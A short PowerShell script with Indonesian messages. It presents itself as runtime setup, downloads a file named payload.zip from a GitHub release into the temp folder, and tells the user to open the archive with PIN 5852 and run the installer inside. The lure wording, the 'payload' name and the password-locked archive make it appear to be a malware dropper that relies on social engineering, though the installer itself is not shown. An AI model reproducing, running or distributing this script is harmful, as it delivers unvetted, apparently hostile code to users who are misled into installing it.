$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-g5.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/prasanthalagesan/peroxy-g5/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
